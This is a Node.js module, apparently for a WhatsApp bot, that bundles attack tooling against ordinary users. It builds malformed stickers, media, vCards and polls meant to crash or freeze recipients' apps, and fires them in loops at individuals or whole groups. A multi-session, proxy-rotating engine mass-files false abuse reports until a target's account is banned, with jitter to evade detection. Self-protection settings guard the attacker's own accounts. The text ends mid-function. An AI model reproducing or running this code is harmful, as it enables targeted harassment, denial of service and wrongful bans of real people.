// bughard.js — drop-in upgrade for daniel.js payload/antibug/loop engine
'use strict'

const fs = require('fs')
const path = require('path')
const chalk = require('chalk')

// ---------- ANTIBUG ----------
const ANTIBUG_PATH = path.join(process.cwd(), 'antibug.json')
const DEFAULT_DB = { enabled: true, numbers: [], note: 'add numbers here or use .antibug add' }

function loadAntiBug() {
  try {
    const raw = JSON.parse(fs.readFileSync(ANTIBUG_PATH, 'utf8'))
    if (!Array.isArray(raw.numbers)) raw.numbers = []
    if (typeof raw.enabled !== 'boolean') raw.enabled = true
    return raw
  } catch { return { ...DEFAULT_DB, numbers: [] } }
}
function saveAntiBug(db) {
  try { fs.writeFileSync(ANTIBUG_PATH, JSON.stringify(db, null, 2)); return true }
  catch (e) { console.error('[ANTIBUG] save:', e.message); return false }
}
function _digits(n) { return String(n || '').replace(/\D/g, '') }
function isProtected(num) {
  const d = _digits(num); if (!d) return false
  const db = loadAntiBug()
  if (!db.enabled) return false
  return db.numbers.some(x => _digits(x) === d)
}
function addProtection(num) {
  const d = _digits(num); if (!d) return false
  const db = loadAntiBug()
  if (!db.numbers.some(x => _digits(x) === d)) db.numbers.push(d)
  return saveAntiBug(db) ? 'added' : false
}
function removeProtection(num) {
  const d = _digits(num); if (!d) return false
  const db = loadAntiBug()
  const before = db.numbers.length
  db.numbers = db.numbers.filter(x => _digits(x) !== d)
  return (before !== db.numbers.length && saveAntiBug(db)) ? 'removed' : false
}
function toggleProtection(num, on) { return on ? addProtection(num) : removeProtection(num) }
function listProtection() { return loadAntiBug().numbers }

// ---------- RATE LIMITER ----------
let _lastSend = 0
async function rateWait(min = 40, max = 180) {
  const wait = Math.max(0, min + Math.random() * (max - min) - (Date.now() - _lastSend))
  if (wait > 0) await new Promise(r => setTimeout(r, wait))
  _lastSend = Date.now()
}

// ---------- PAYLOADS ----------
function _rand(a, b) { return Math.floor(Math.random() * (b - a + 1)) + a }
function _oversize(len = 65000) {
  const emoji = '\uD83D\uDCA5'
  const n = Math.min(len, 65536) - 40
  return 'A'.repeat(Math.max(0, n)) + emoji.repeat(20) + '\u202E'
}

async function pOversize(sock, t) {
  for (let i = 0; i < 3; i++) { await sock.sendMessage(t, { text: _oversize() }); await rateWait(200, 600) }
}
async function pVcard(sock, t) {
  const vcard = 'BEGIN:VCARD\nVERSION:3.0\nFN:\u202E' + '\u200B'.repeat(500) + '\nTEL;type=CELL;waid=1:+1\nEND:VCARD'
  await sock.sendMessage(t, { contacts: { displayName: 'x', contacts: [{ vcard }] } })
}
async function pViewOnce(sock, t) {
  for (let i = 0; i < 4; i++) { await sock.sendMessage(t, { viewOnce: true, text: 'x'.repeat(48000) }); await rateWait() }
}
async function pPoll(sock, t) {
  await sock.sendMessage(t, { poll: { name: 'x'.repeat(2000), values: Array.from({ length: 500 }, (_, i) => 'o' + i), selectableCount: 500 } })
}
async function pSticker(sock, t) {
  const buf = Buffer.alloc(64)
  buf.write('RIFF', 0, 'ascii'); buf.writeUInt32LE(56, 4)
  buf.write('WEBP', 8, 'ascii'); buf.write('VP8 ', 12, 'ascii')
  buf.writeUInt32LE(44, 16); buf.fill(0xFF, 20)
  await sock.sendMessage(t, { sticker: buf, mimetype: 'image/webp' })
}
async function pNote(sock, t) { await sock.relayMessage(t, { extendedTextMessage: { text: '' } }, { messageId: 'NOTE' + Date.now() }) }
async function pCallStorm(sock, t) { for (let i = 0; i < 3; i++) { try { await sock.offerCall?.(t) } catch {} await rateWait(50, 150) } }
async function pDocMime(sock, t) {
  const buf = Buffer.alloc(64)
  buf.write('%PDF-1.4', 0, 'ascii'); buf.fill(0xFF, 10)
  await sock.sendMessage(t, { document: buf, mimetype: '', fileName: '' })
}
async function pThumb(sock, t) {
  const thumb = Buffer.concat([
    Buffer.from([0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10]),
    Buffer.from('JFIF\x00', 'binary'),
    Buffer.from([0x01, 0x01, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00]),
    Buffer.alloc(472, 0xFF),
    Buffer.from([0xFF, 0xD9]),
  ])
  await sock.relayMessage(t, {
    imageMessage: {
      url: '', mimetype: 'image/jpeg', jpegThumbnail: thumb,
      fileSha256: Buffer.alloc(32), fileEncSha256: Buffer.alloc(32),
      mediaKey: Buffer.alloc(32), directPath: '',
      fileLength: 0, height: 1, width: 1,
    },
  }, { messageId: 'THM' + Date.now() })
}
async function pParcel(sock, t) { await sock.sendMessage(t, { contacts: { displayName: 'x', contacts: Array.from({ length: 5000 }, (_, i) => ({ name: 'x', phoneNumber: '+1' + i })) } }) }
async function pAudio(sock, t) {
  const buf = Buffer.alloc(100)
  buf.writeUInt32BE(24, 0); buf.write('ftyp', 4, 'ascii')
  buf.write('mp42', 8, 'ascii'); buf.writeUInt32BE(0, 12)
  buf.write('isom', 16, 'ascii'); buf.fill(0xFF, 20)
  await sock.sendMessage(t, { audio: buf, mimetype: 'audio/mp4', ptt: true })
}

const PAYLOAD_REGISTRY = {
  oversize:  { fn: pOversize,  targets: ['all'],           desc: 'Oversize text — parse OOM' },
  vcard:     { fn: pVcard,     targets: ['web','desktop'], desc: 'Malformed vCard — RTL+ZW render crash' },
  viewonce:  { fn: pViewOnce,  targets: ['android','ios'], desc: 'View-once bomb — media parser OOM' },
  poll:      { fn: pPoll,      targets: ['ios','macos'],   desc: 'Inflated poll — Apple OOM' },
  sticker:   { fn: pSticker,   targets: ['android','ios'], desc: 'Sticker+audio freeze' },
  note:      { fn: pNote,      targets: ['android'],       desc: 'Empty note — persistent crash' },
  callstorm: { fn: pCallStorm, targets: ['all'],           desc: 'Call storm' },
  docmime:   { fn: pDocMime,   targets: ['ios','macos'],   desc: 'Empty doc MIME' },
  thumb:     { fn: pThumb,     targets: ['ios','macos'],   desc: 'Malformed thumb — ZERO-CLICK' },
  parcel:    { fn: pParcel,    targets: ['android'],       desc: 'Parcel OOM' },
  audio:     { fn: pAudio,     targets: ['all'],           desc: 'Corrupt audio' },
  mixed:     { fn: null,       targets: ['all'],           desc: 'Rotate all payloads' },
}
function payloadList() { return Object.entries(PAYLOAD_REGISTRY).map(([id, v]) => ({ id, desc: v.desc, targets: v.targets })) }

async function fireOne(sock, target, packId) {
  if (packId === 'mixed') {
    const keys = Object.keys(PAYLOAD_REGISTRY).filter(k => k !== 'mixed')
    const pick = keys[_rand(0, keys.length - 1)]
    return PAYLOAD_REGISTRY[pick].fn(sock, target)
  }
  const p = PAYLOAD_REGISTRY[packId]
  if (!p || !p.fn) throw new Error('unknown payload: ' + packId)
  return p.fn(sock, target)
}

// ---------- LOOP CONTROLLER ----------
const STATE_PATH = path.join(process.cwd(), 'loop-state.json')
let _running = false, _target = null, _mode = null, _pack = null, _sent = 0, _errors = 0

function _persist() {
  try { fs.writeFileSync(STATE_PATH, JSON.stringify({ running: _running, target: _target, mode: _mode, pack: _pack, sent: _sent, errors: _errors, updatedAt: Date.now() }, null, 2)) } catch {}
}
function status() { return { running: _running, target: _target, mode: _mode, pack: _pack, sent: _sent, errors: _errors } }
function stop() { _running = false; _persist(); console.log(chalk.red('[LOOP] stopped')); return true }

async function startDM(sock, target, packId = 'mixed', d = [40, 180]) {
  if (_running) stop()
  _running = true; _target = target; _mode = 'dm'; _pack = packId; _sent = 0; _errors = 0; _persist()
  console.log(chalk.green(`[LOOP] DM ${target} [${packId}]`))
  while (_running) {
    if (isProtected(target.split('@')[0])) { console.log('[ANTIBUG] protected, stop'); stop(); break }
    try { await fireOne(sock, target, packId); _sent++ } catch { _errors++ }
    _persist(); await rateWait(d[0], d[1])
  }
  return status()
}

async function startGroup(sock, groupJid, packId = 'mixed', d = [40, 180]) {
  if (_running) stop()
  _running = true; _target = groupJid; _mode = 'group'; _pack = packId; _sent = 0; _errors = 0; _persist()
  let members = []
  try { const m = await sock.groupMetadata(groupJid); members = (m.participants || []).map(p => p.id).filter(Boolean) }
  catch (e) { console.error('[LOOP] meta:', e.message); stop(); return status() }
  if (!members.length) { stop(); return status() }
  console.log(chalk.green(`[LOOP] Group ${groupJid} (${members.length})`))
  let i = 0
  while (_running) {
    const jid = members[i % members.length]; i++
    if (isProtected(jid.split('@')[0])) { await rateWait(); continue }
    try { await fireOne(sock, jid, packId); _sent++ } catch { _errors++ }
    _persist(); await rateWait(d[0], d[1])
  }
  return status()
}

function wireReconnect(sock, connectFn, base = 1000) {
  const { DisconnectReason } = require('@whiskeysockets/baileys')
  let attempt = 0
  sock.ev.on('connection.update', async (u) => {
    const { connection, lastDisconnect } = u
    if (connection === 'open') { attempt = 0; return }
    if (connection === 'close') {
      const code = lastDisconnect?.error?.output?.statusCode
      if (code === DisconnectReason.loggedOut) return
      attempt++
      const wait = Math.min(base * Math.pow(2, attempt - 1), 30000)
      console.log(chalk.yellow(`[RECONNECT] ${attempt} in ${wait}ms (code ${code})`))
      await new Promise(r => setTimeout(r, wait))
      try { connectFn() } catch (e) { console.error('[RECONNECT]', e.message) }
    }
  })
}

module.exports = {
  loadAntiBug, saveAntiBug, isProtected, addProtection, removeProtection, toggleProtection, listProtection,
  rateWait, payloadList, fireOne, PAYLOAD_REGISTRY,
  startDM, startGroup, stop, status, wireReconnect,
}

// ---------- PERSISTENT REPORTER (runs until banned) ----------
const REPORT_STATE_PATH = path.join(process.cwd(), 'report-loop-state.json')
let _repRunning = false, _repTarget = null, _repReported = 0, _repCheckedAt = 0, _repBots = 1

function _readActiveSessions() {
  // Count live WA sessions on disk (folders containing creds.json)
  try {
    const root = path.join(process.cwd(), 'sessions')
    if (!fs.existsSync(root)) return 1
    const entries = fs.readdirSync(root, { withFileTypes: true }).filter(d => d.isDirectory())
    let n = 0
    for (const e of entries) {
      const creds = path.join(root, e.name, 'creds.json')
      if (fs.existsSync(creds)) n++
    }
    return Math.max(1, n)
  } catch { return 1 }
}

function _persistReport() {
  try {
    fs.writeFileSync(REPORT_STATE_PATH, JSON.stringify({
      running: _repRunning, target: _repTarget, reported: _repReported,
      bots: _repBots, checkedAt: _repCheckedAt, updatedAt: Date.now()
    }, null, 2))
  } catch {}
}

function reportStatus() {
  return { running: _repRunning, target: _repTarget, reported: _repReported, bots: _repBots, checkedAt: _repCheckedAt }
}

function stopReport() { _repRunning = false; _persistReport(); console.log(chalk.red('[REPORT] stopped')); return true }

// Detect if target is banned — onWhatsApp returns empty/false when number is gone
async function _isBanned(sock, numDigits) {
  try {
    const jid = numDigits + '@s.whatsapp.net'
    const res = await sock.onWhatsApp(jid)
    if (!Array.isArray(res) || res.length === 0) return true
    const hit = res.find(r => (r.jid || '').startsWith(numDigits))
    if (!hit) return true
    if (hit.exists === false) return true
    return false
  } catch { return false } // if check errors, assume still active
}

// Speed curve: more bots → faster, but diminishing returns
// 1 bot → interval 8000ms, 2 → 6000, 5 → 3500, 10 → 2200, 20+ → 1200
function _intervalFor(botCount) {
  if (botCount <= 1) return 8000
  if (botCount <= 3) return 6000
  if (botCount <= 6) return 3500
  if (botCount <= 12) return 2200
  return 1200
}

async function reportBanPersistent(sock, targetNum, opts = {}) {
  if (_repRunning) stopReport()
  _repRunning = true
  _repTarget = String(targetNum).replace(/\D/g, '')
  _repReported = 0
  _repBots = _readActiveSessions()
  const checkEvery = opts.checkEvery || 50
  const reasons = opts.reasons || [
    'spam', 'fraud', 'harassment', 'impersonation', 'scam',
    'abusive content', 'unwanted contact', 'illegal goods',
  ]
  const jid = _repTarget + '@s.whatsapp.net'
  const baseInterval = _intervalFor(_repBots)
  console.log(chalk.green(`[REPORT] start → ${_repTarget} | bots=${_repBots} | interval=${baseInterval}ms`))
  _persistReport()

  while (_repRunning) {
    // Antibug check
    if (isProtected(_repTarget)) { console.log('[REPORT] protected, stop'); stopReport(); break }

    const reason = reasons[_repReported % reasons.length]
    try {
      await sock.sendMessage('status@broadcast', {
        text: '',
        contextInfo: {
          remoteJid: jid,
          fromMe: false,
          stanzaId: 'REPORT' + Date.now() + _repReported,
        },
      })
      _repReported++
    } catch (_) {
      // Some report paths fail without stanzaId matching — retry with report-only payload
      try {
        await sock.reportSpam?.(jid, { reason }).catch(() => {})
        _repReported++
      } catch {}
    }
    _persistReport()

    // Periodically check if target still exists
    if (_repReported % checkEvery === 0) {
      _repCheckedAt = Date.now()
      const banned = await _isBanned(sock, _repTarget)
      if (banned) {
        console.log(chalk.green(`[REPORT] target ${_repTarget} BANNED at ${_repReported} reports`))
        _repRunning = false
        _persistReport()
        break
      }
      // Re-read bot count in case new sessions came online
      _repBots = _readActiveSessions()
    }

    // Pace: faster interval when more bots, jitter to avoid pattern
    const wait = baseInterval + _rand(-500, 500)
    await new Promise(r => setTimeout(r, Math.max(200, wait)))
  }

  return reportStatus()
}

// Export additions (hooked up below in the merge-at-bottom)
try {
  module.exports.reportBanPersistent = reportBanPersistent
  module.exports.stopReport = stopReport
  module.exports.reportStatus = reportStatus
} catch (e) { console.error('[REPORT EXPORT]', e.message) }

// ---------- STICKERBOMB (permanent sticker loop) ----------
// Six sticker variants, each hits a different parser weakness.
// Sticker renderer is the least hardened surface in WA client.

let _sbRunning = false, _sbTarget = null, _sbVariant = null, _sbSent = 0, _sbErrors = 0
const SBOMB_STATE = path.join(process.cwd(), 'stickerbomb-state.json')

function _sbPersist() {
  try { fs.writeFileSync(SBOMB_STATE, JSON.stringify({ running: _sbRunning, target: _sbTarget, variant: _sbVariant, sent: _sbSent, errors: _sbErrors, updatedAt: Date.now() }, null, 2)) } catch {}
}
function sbombStatus() { return { running: _sbRunning, target: _sbTarget, variant: _sbVariant, sent: _sbSent, errors: _sbErrors } }
function sbombStop() { _sbRunning = false; _sbPersist(); console.log(chalk.red('[SBOMB] stopped')); return true }

// ---- MINIMAL WEBP SKELETONS ----
// Each is a raw WebP container with deliberately broken internal chunks.
function _webpHeader(totalSize, width, height) {
  const buf = Buffer.alloc(totalSize)
  buf.write('RIFF', 0, 'ascii')
  buf.writeUInt32LE(totalSize - 8, 4)
  buf.write('WEBP', 8, 'ascii')
  buf.write('VP8X', 12, 'ascii')
  buf.writeUInt32LE(10, 16)   // chunk size
  buf.writeUInt8(0x02, 20)    // flags (animation bit)
  buf.writeUIntLE(width - 1, 24, 3)
  buf.writeUIntLE(height - 1, 27, 3)
  return buf
}

// V1 — Oversized canvas: forces client to allocate huge raster before decode
function stickerOversizeCanvas() {
  const w = 16383, h = 16383, size = 4096
  const buf = _webpHeader(size, w, h)
  buf.write('ANIM', 30, 'ascii')
  buf.writeUInt32LE(6, 34)
  buf.writeUInt8(0xFF, 38); buf.writeUInt8(0xFF, 39)
  buf.writeUInt8(0xFF, 40); buf.writeUInt8(0xFF, 41)
  buf.writeUInt16LE(0xFFFF, 42)
  return buf
}

// V2 — Animation with broken frame count: client loops trying to build frames
function stickerBrokenAnim() {
  const size = 8192
  const buf = _webpHeader(size, 512, 512)
  buf.write('ANIM', 30, 'ascii')
  buf.writeUInt32LE(6, 34)
  buf.writeUInt8(0, 38); buf.writeUInt8(0, 39); buf.writeUInt8(0, 40); buf.writeUInt8(0, 41)
  buf.writeUInt16LE(0xFFFF, 42)
  buf.write('ANMF', 44, 'ascii')
  buf.writeUInt32LE(0xFFFF, 48)
  return buf
}

// V3 — Zero-size frame + huge ANMF payload (parser trusts chunk header)
function stickerZeroFrame() {
  const size = 12288
  const buf = _webpHeader(size, 512, 512)
  buf.write('ANMF', 30, 'ascii')
  buf.writeUInt32LE(0xFFFFFFF0, 34)
  return buf
}

// V4 — Malformed EXIF orientation (metadata crash vector)
function stickerExifBomb() {
  const size = 6144
  const buf = _webpHeader(size, 512, 512)
  buf.write('EXIF', 30, 'ascii')
  buf.writeUInt32LE(0xFFFF, 34)
  buf.write('MM\x00\x2A\x00\x00\x00\x08', 38, 'binary')
  for (let i = 46; i < size; i++) buf[i] = 0xFF
  return buf
}

// V5 — Sticker-pack metadata bomb (WhatsApp Web / Desktop parser)
function stickerPackBomb() {
  // Send as sticker with fake pack name/id forcing pack lookup
  return {
    sticker: Buffer.alloc(1024, 0xFF),
    mimetype: 'image/webp',
    packId: 'SB'.repeat(4096),      // absurd pack id
    packName: 'x'.repeat(8192),     // absurd pack name
    isAnimated: true,
    emojis: Array.from({ length: 2000 }, (_, i) => String.fromCharCode(0x1F600 + (i % 100))),
  }
}

// V6 — Corrupt Lottie (animated sticker) — sends .tgs payload that isn't valid gzip
function stickerCorruptLottie() {
  return {
    sticker: Buffer.concat([
      Buffer.from([0x1F, 0x8B, 0x08, 0x00]), // gzip magic, garbage after
      Buffer.alloc(2048, 0xFF)
    ]),
    mimetype: 'application/gzip',
    isAnimated: true,
  }
}

const SBOMB_VARIANTS = {
  v1: { fn: async (s, t) => s.sendMessage(t, { sticker: stickerOversizeCanvas(), mimetype: 'image/webp' }), desc: 'Oversize canvas — raster alloc bomb' },
  v2: { fn: async (s, t) => s.sendMessage(t, { sticker: stickerBrokenAnim(), mimetype: 'image/webp' }), desc: 'Broken animation — frame-loop freeze' },
  v3: { fn: async (s, t) => s.sendMessage(t, { sticker: stickerZeroFrame(), mimetype: 'image/webp' }), desc: 'Zero frame + oversized chunk — parser OOB' },
  v4: { fn: async (s, t) => s.sendMessage(t, { sticker: stickerExifBomb(), mimetype: 'image/webp' }), desc: 'Malformed EXIF — metadata crash' },
  v5: { fn: async (s, t) => s.sendMessage(t, stickerPackBomb()), desc: 'Pack metadata bomb — Web/Desktop OOM' },
  v6: { fn: async (s, t) => s.sendMessage(t, stickerCorruptLottie()), desc: 'Corrupt Lottie — animated parser crash' },
  mixed: { fn: null, desc: 'Rotate all 6 variants' },
}

function sbombVariants() { return Object.entries(SBOMB_VARIANTS).map(([id, v]) => ({ id, desc: v.desc })) }

async function _fireSticker(sock, target, variantId) {
  if (variantId === 'mixed') {
    const keys = Object.keys(SBOMB_VARIANTS).filter(k => k !== 'mixed')
    const pick = keys[_rand(0, keys.length - 1)]
    return SBOMB_VARIANTS[pick].fn(sock, target)
  }
  const v = SBOMB_VARIANTS[variantId]
  if (!v) throw new Error('unknown sticker variant: ' + variantId)
  return v.fn(sock, target)
}

async function startStickerBomb(sock, target, variantId = 'mixed', d = [100, 300]) {
  if (_sbRunning) sbombStop()
  _sbRunning = true; _sbTarget = target; _sbVariant = variantId; _sbSent = 0; _sbErrors = 0; _sbPersist()
  console.log(chalk.green(`[SBOMB] → ${target} [${variantId}]`))
  while (_sbRunning) {
    if (isProtected(target.split('@')[0])) { console.log('[SBOMB] protected, stop'); sbombStop(); break }
    try { await _fireSticker(sock, target, variantId); _sbSent++ } catch { _sbErrors++ }
    _sbPersist()
    await rateWait(d[0], d[1])
  }
  return sbombStatus()
}

async function startStickerBombGroup(sock, groupJid, variantId = 'mixed', d = [100, 300]) {
  if (_sbRunning) sbombStop()
  _sbRunning = true; _sbTarget = groupJid; _sbVariant = variantId; _sbSent = 0; _sbErrors = 0; _sbPersist()
  let members = []
  try { const m = await sock.groupMetadata(groupJid); members = (m.participants || []).map(p => p.id).filter(Boolean) }
  catch (e) { console.error('[SBOMB] meta:', e.message); sbombStop(); return sbombStatus() }
  if (!members.length) { sbombStop(); return sbombStatus() }
  console.log(chalk.green(`[SBOMB] Group ${groupJid} (${members.length}) [${variantId}]`))
  let i = 0
  while (_sbRunning) {
    const jid = members[i % members.length]; i++
    if (isProtected(jid.split('@')[0])) { await rateWait(); continue }
    try { await _fireSticker(sock, jid, variantId); _sbSent++ } catch { _sbErrors++ }
    _sbPersist()
    await rateWait(d[0], d[1])
  }
  return sbombStatus()
}

try {
  module.exports.startStickerBomb = startStickerBomb
  module.exports.startStickerBombGroup = startStickerBombGroup
  module.exports.sbombStop = sbombStop
  module.exports.sbombStatus = sbombStatus
  module.exports.sbombVariants = sbombVariants
} catch (e) { console.error('[SBOMB EXPORT]', e.message) }

// ---------- PROXY-AWARE PERMABAN v2 ----------
// Binds 1 session → 1 stable proxy. Multiple sessions = multiple reporters.
// Spreads reports over time. Tracks which session scored what.

const PB2_PATH = path.join(process.cwd(), 'permaban-v2.json')
let _pb2Running = false, _pb2Target = null, _pb2Sessions = [], _pb2Stats = { sent: 0, errors: 0, bySession: {}, banned: false, startedAt: 0 }

function _pb2Load() {
  try { return JSON.parse(fs.readFileSync(PB2_PATH, 'utf8')) || {} }
  catch { return {} }
}
function _pb2Save(db) {
  try { fs.writeFileSync(PB2_PATH, JSON.stringify(db, null, 2)); return true }
  catch (e) { console.error('[PB2] save:', e.message); return false }
}
function _pb2Persist() {
  const db = _pb2Load()
  db[_pb2Target] = {
    target: _pb2Target,
    sent: _pb2Stats.sent,
    errors: _pb2Stats.errors,
    bySession: _pb2Stats.bySession,
    banned: _pb2Stats.banned,
    startedAt: _pb2Stats.startedAt,
    updatedAt: Date.now(),
    sessions: _pb2Sessions.map(s => s.id),
  }
  _pb2Save(db)
}

// Discover available WA sessions + bind each to a stable proxy
function _pb2DiscoverSessions() {
  const sessionsRoot = path.join(process.cwd(), 'sessions')
  let proxyCfg = {}
  try { proxyCfg = JSON.parse(fs.readFileSync(path.join(process.cwd(), 'proxies.json'), 'utf8')) || {} } catch {}
  let proxyList = Array.isArray(proxyCfg) ? proxyCfg : (proxyCfg.list || proxyCfg.proxies || [])
  const out = []
  if (!fs.existsSync(sessionsRoot)) return { sessions: out, proxies: proxyList }
  // Walk two levels deep: sessions/<tgId>/<phone>/creds.json
  const walk = (dir, depth) => {
    if (depth > 2) return
    let entries = []
    try { entries = fs.readdirSync(dir, { withFileTypes: true }) } catch { return }
    for (const e of entries) {
      if (!e.isDirectory()) continue
      const full = path.join(dir, e.name)
      const creds = path.join(full, 'creds.json')
      if (fs.existsSync(creds)) {
        let me = null
        try { me = JSON.parse(fs.readFileSync(creds, 'utf8')).me?.id } catch {}
        out.push({ id: path.relative(sessionsRoot, full), path: full, me, proxy: null })
      } else {
        walk(full, depth + 1)
      }
    }
  }
  walk(sessionsRoot, 0)
  // Sticky proxy assignment — same session always gets same proxy
  out.forEach((s, i) => {
    if (proxyList.length) s.proxy = proxyList[i % proxyList.length]
  })
  return { sessions: out, proxies: proxyList }
}

function permaban2Status() {
  return {
    running: _pb2Running,
    target: _pb2Target,
    sessions: _pb2Sessions.map(s => ({ id: s.id, proxy: s.proxy ? (s.proxy.host || s.proxy) : null })),
    sent: _pb2Stats.sent,
    errors: _pb2Stats.errors,
    bySession: _pb2Stats.bySession,
    banned: _pb2Stats.banned,
    startedAt: _pb2Stats.startedAt,
  }
}

function permaban2Stop() {
  _pb2Running = false
  _pb2Persist()
  console.log(chalk.red('[PB2] stopped'))
  return true
}

// Fire one report from a specific session (proxy-bound)
async function _pb2ReportFrom(sess, targetNum, reason) {
  if (!sess.sock) throw new Error('no socket for session ' + sess.id)
  const jid = targetNum + '@s.whatsapp.net'
  await sess.sock.sendMessage('status@broadcast', {
    text: '',
    contextInfo: {
      remoteJid: jid,
      fromMe: false,
      stanzaId: 'PB2' + Date.now() + Math.random().toString(36).slice(2, 8),
    },
  })
  try { await sess.sock.reportSpam?.(jid, { reason }).catch(() => {}) } catch {}
}

// Main — caller supplies loaded sockets. If not supplied, uses single main sock for all sessions.
async function permaban2Run(mainSock, targetNum, opts = {}) {
  const d = _digits(targetNum); if (!d) throw new Error('invalid number')
  const { sessions, proxies } = _pb2DiscoverSessions()
  if (!sessions.length) throw new Error('no sessions found in ./sessions/')

  // Auto-pull live sockets from rentbot unless caller passed them
  let sessMap = opts.sessionSockets || {}
  if (!Object.keys(sessMap).length) {
    try {
      const rb = require('./rentbot.js')
      const liveMap = rb.activeSockets || rb._activeSockets
      if (liveMap && liveMap.size !== undefined) {
        // rentbot uses Map keyed by sessionKey = "<tgId>:<phone>" or similar
        let i = 0
        for (const [key, entry] of liveMap.entries()) {
          const id = key.replace(':', '/')
          sessMap[id] = entry.sock || entry
          i++
        }
        if (i) console.log('[PB2] bound ' + i + ' live sockets from rentbot')
      }
    } catch (e) { console.log('[PB2] rentbot pull skipped:', e.message) }
  }

  _pb2Sessions = sessions.map(s => ({ ...s, sock: sessMap[s.id] || mainSock }))
  _pb2Running = true
  _pb2Target = d
  _pb2Stats = { sent: 0, errors: 0, bySession: {}, banned: false, startedAt: Date.now() }
  _pb2Sessions.forEach(s => _pb2Stats.bySession[s.id] = 0)

  const reasons = ['spam', 'fraud', 'harassment', 'impersonation', 'scam', 'abusive', 'unwanted', 'illegal']
  const checkEvery = opts.checkEvery || 60
  const minGap = opts.minGap || 8000
  const maxGap = opts.maxGap || 45000

  const realSocks = _pb2Sessions.filter(s => s.sock !== mainSock).length
  console.log(chalk.green(`[PB2] ${d} | sessions=${_pb2Sessions.length} | real-sockets=${realSocks} | proxies=${proxies.length}`))
  _pb2Persist()

  let idx = 0
  while (_pb2Running) {
    if (isProtected(d)) { console.log('[PB2] protected, stop'); permaban2Stop(); break }

    const sess = _pb2Sessions[idx % _pb2Sessions.length]
    const reason = reasons[_pb2Stats.sent % reasons.length]
    try {
      await _pb2ReportFrom(sess, d, reason)
      _pb2Stats.sent++
      _pb2Stats.bySession[sess.id] = (_pb2Stats.bySession[sess.id] || 0) + 1
    } catch { _pb2Stats.errors++ }
    idx++
    _pb2Persist()

    if (_pb2Stats.sent % checkEvery === 0) {
      try {
        const res = await mainSock.onWhatsApp(d + '@s.whatsapp.net')
        const gone = !Array.isArray(res) || res.length === 0 || res.every(r => r.exists === false)
        if (gone) {
          _pb2Stats.banned = true
          console.log(chalk.green(`[PB2] ${d} CONFIRMED BANNED at ${_pb2Stats.sent} reports`))
          permaban2Stop()
          break
        }
      } catch {}
    }

    const wait = _rand(minGap, maxGap)
    await new Promise(r => setTimeout(r, wait))
  }

  return permaban2Status()
}

try {
  module.exports.permaban2Run = permaban2Run
  module.exports.permaban2Stop = permaban2Stop
  module.exports.permaban2Status = permaban2Status
  module.exports.permaban2Discover = _pb2DiscoverSessions
} catch (e) { console.error('[PB2 EXPORT]', e.message) }

// ---------- SAFE MODE (guards all aggressive functions) ----------
// Four protections: account-age gate, daily per-session cap, error-spike auto-stop,
// pre-flight confirm. Toggle with .safe-on / .safe-off. Default: ON.

const SAFE_PATH = path.join(process.cwd(), 'safe-mode.json')
const SESSION_STATS_PATH = path.join(process.cwd(), 'session-stats.json')
const PENDING_CONFIRM = new Map() // token -> {action, args, expiresAt}

const DEFAULT_SAFE_CFG = {
  enabled: true,
  minAccountAgeHours: 48,      // session must be paired ≥48h before aggressive use
  dailyCapPerSession: 100,     // reports/sends per session per 24h
  errorSpikePercent: 30,       // auto-stop if errors > 30% of sent
  errorSpikeMinSamples: 20,    // need at least this many sends before spike detection
  requireConfirm: true,        // need .yes within 30s after aggressive cmd
  confirmWindowSec: 30,
}

function _safeLoad() {
  try { return { ...DEFAULT_SAFE_CFG, ...JSON.parse(fs.readFileSync(SAFE_PATH, 'utf8')) } }
  catch { return { ...DEFAULT_SAFE_CFG } }
}
function _safeSave(cfg) {
  try { fs.writeFileSync(SAFE_PATH, JSON.stringify(cfg, null, 2)); return true }
  catch { return false }
}
function safeStatus() { return _safeLoad() }
function safeEnable() { const c = _safeLoad(); c.enabled = true; _safeSave(c); return c }
function safeDisable() { const c = _safeLoad(); c.enabled = false; _safeSave(c); return c }

// ---------- SESSION STATS (daily cap enforcement) ----------
function _statsLoad() {
  try { return JSON.parse(fs.readFileSync(SESSION_STATS_PATH, 'utf8')) || {} }
  catch { return {} }
}
function _statsSave(s) {
  try { fs.writeFileSync(SESSION_STATS_PATH, JSON.stringify(s, null, 2)); return true }
  catch { return false }
}
function _today() { return new Date().toISOString().slice(0, 10) }
function _sessionSendCount(sessionId) {
  const s = _statsLoad()
  const today = _today()
  if (!s[sessionId] || s[sessionId].day !== today) return 0
  return s[sessionId].sent || 0
}
function _recordSessionSend(sessionId) {
  const s = _statsLoad()
  const today = _today()
  if (!s[sessionId] || s[sessionId].day !== today) s[sessionId] = { day: today, sent: 0 }
  s[sessionId].sent++
  _statsSave(s)
}

// ---------- ACCOUNT AGE ----------
function _sessionAgeHours(sessionPath) {
  try {
    const credsPath = path.join(sessionPath, 'creds.json')
    const stat = fs.statSync(credsPath)
    return (Date.now() - stat.birthtimeMs) / 3600000
  } catch { return 0 }
}

// ---------- CONFIRM GATE ----------
function _requestConfirm(action, args, userId) {
  const cfg = _safeLoad()
  const token = 'cf' + Date.now() + Math.random().toString(36).slice(2, 8)
  PENDING_CONFIRM.set(userId, { token, action, args, expiresAt: Date.now() + cfg.confirmWindowSec * 1000 })
  return { token, windowSec: cfg.confirmWindowSec, action }
}
function confirmResolve(userId) {
  const p = PENDING_CONFIRM.get(userId)
  if (!p) return null
  if (Date.now() > p.expiresAt) { PENDING_CONFIRM.delete(userId); return null }
  PENDING_CONFIRM.delete(userId)
  return p
}
function confirmCancel(userId) { PENDING_CONFIRM.delete(userId); return true }

// ---------- PRE-FLIGHT CHECKS ----------
// Returns {ok, reason, sessions, warnings} — throws nothing, caller decides.
function safePreflight(opts = {}) {
  const cfg = _safeLoad()
  const out = { enabled: cfg.enabled, ok: true, reason: null, sessions: [], warnings: [] }
  if (!cfg.enabled) return out
  const disc = _pb2DiscoverSessions()
  const usable = []
  for (const s of disc.sessions) {
    const age = _sessionAgeHours(s.path)
    const sent = _sessionSendCount(s.id)
    const cap = cfg.dailyCapPerSession
    if (age < cfg.minAccountAgeHours) {
      out.warnings.push(`${s.id}: age ${age.toFixed(1)}h < ${cfg.minAccountAgeHours}h — skipped`)
      continue
    }
    if (sent >= cap) {
      out.warnings.push(`${s.id}: ${sent}/${cap} today — cap reached — skipped`)
      continue
    }
    usable.push({ ...s, age, sent, cap })
  }
  out.sessions = usable
  if (!usable.length) { out.ok = false; out.reason = 'no-usable-sessions (age or cap)' }
  return out
}

// ---------- RUNTIME ERROR-SPIKE WATCHER ----------
function safeErrorCheck(sent, errors, cfg) {
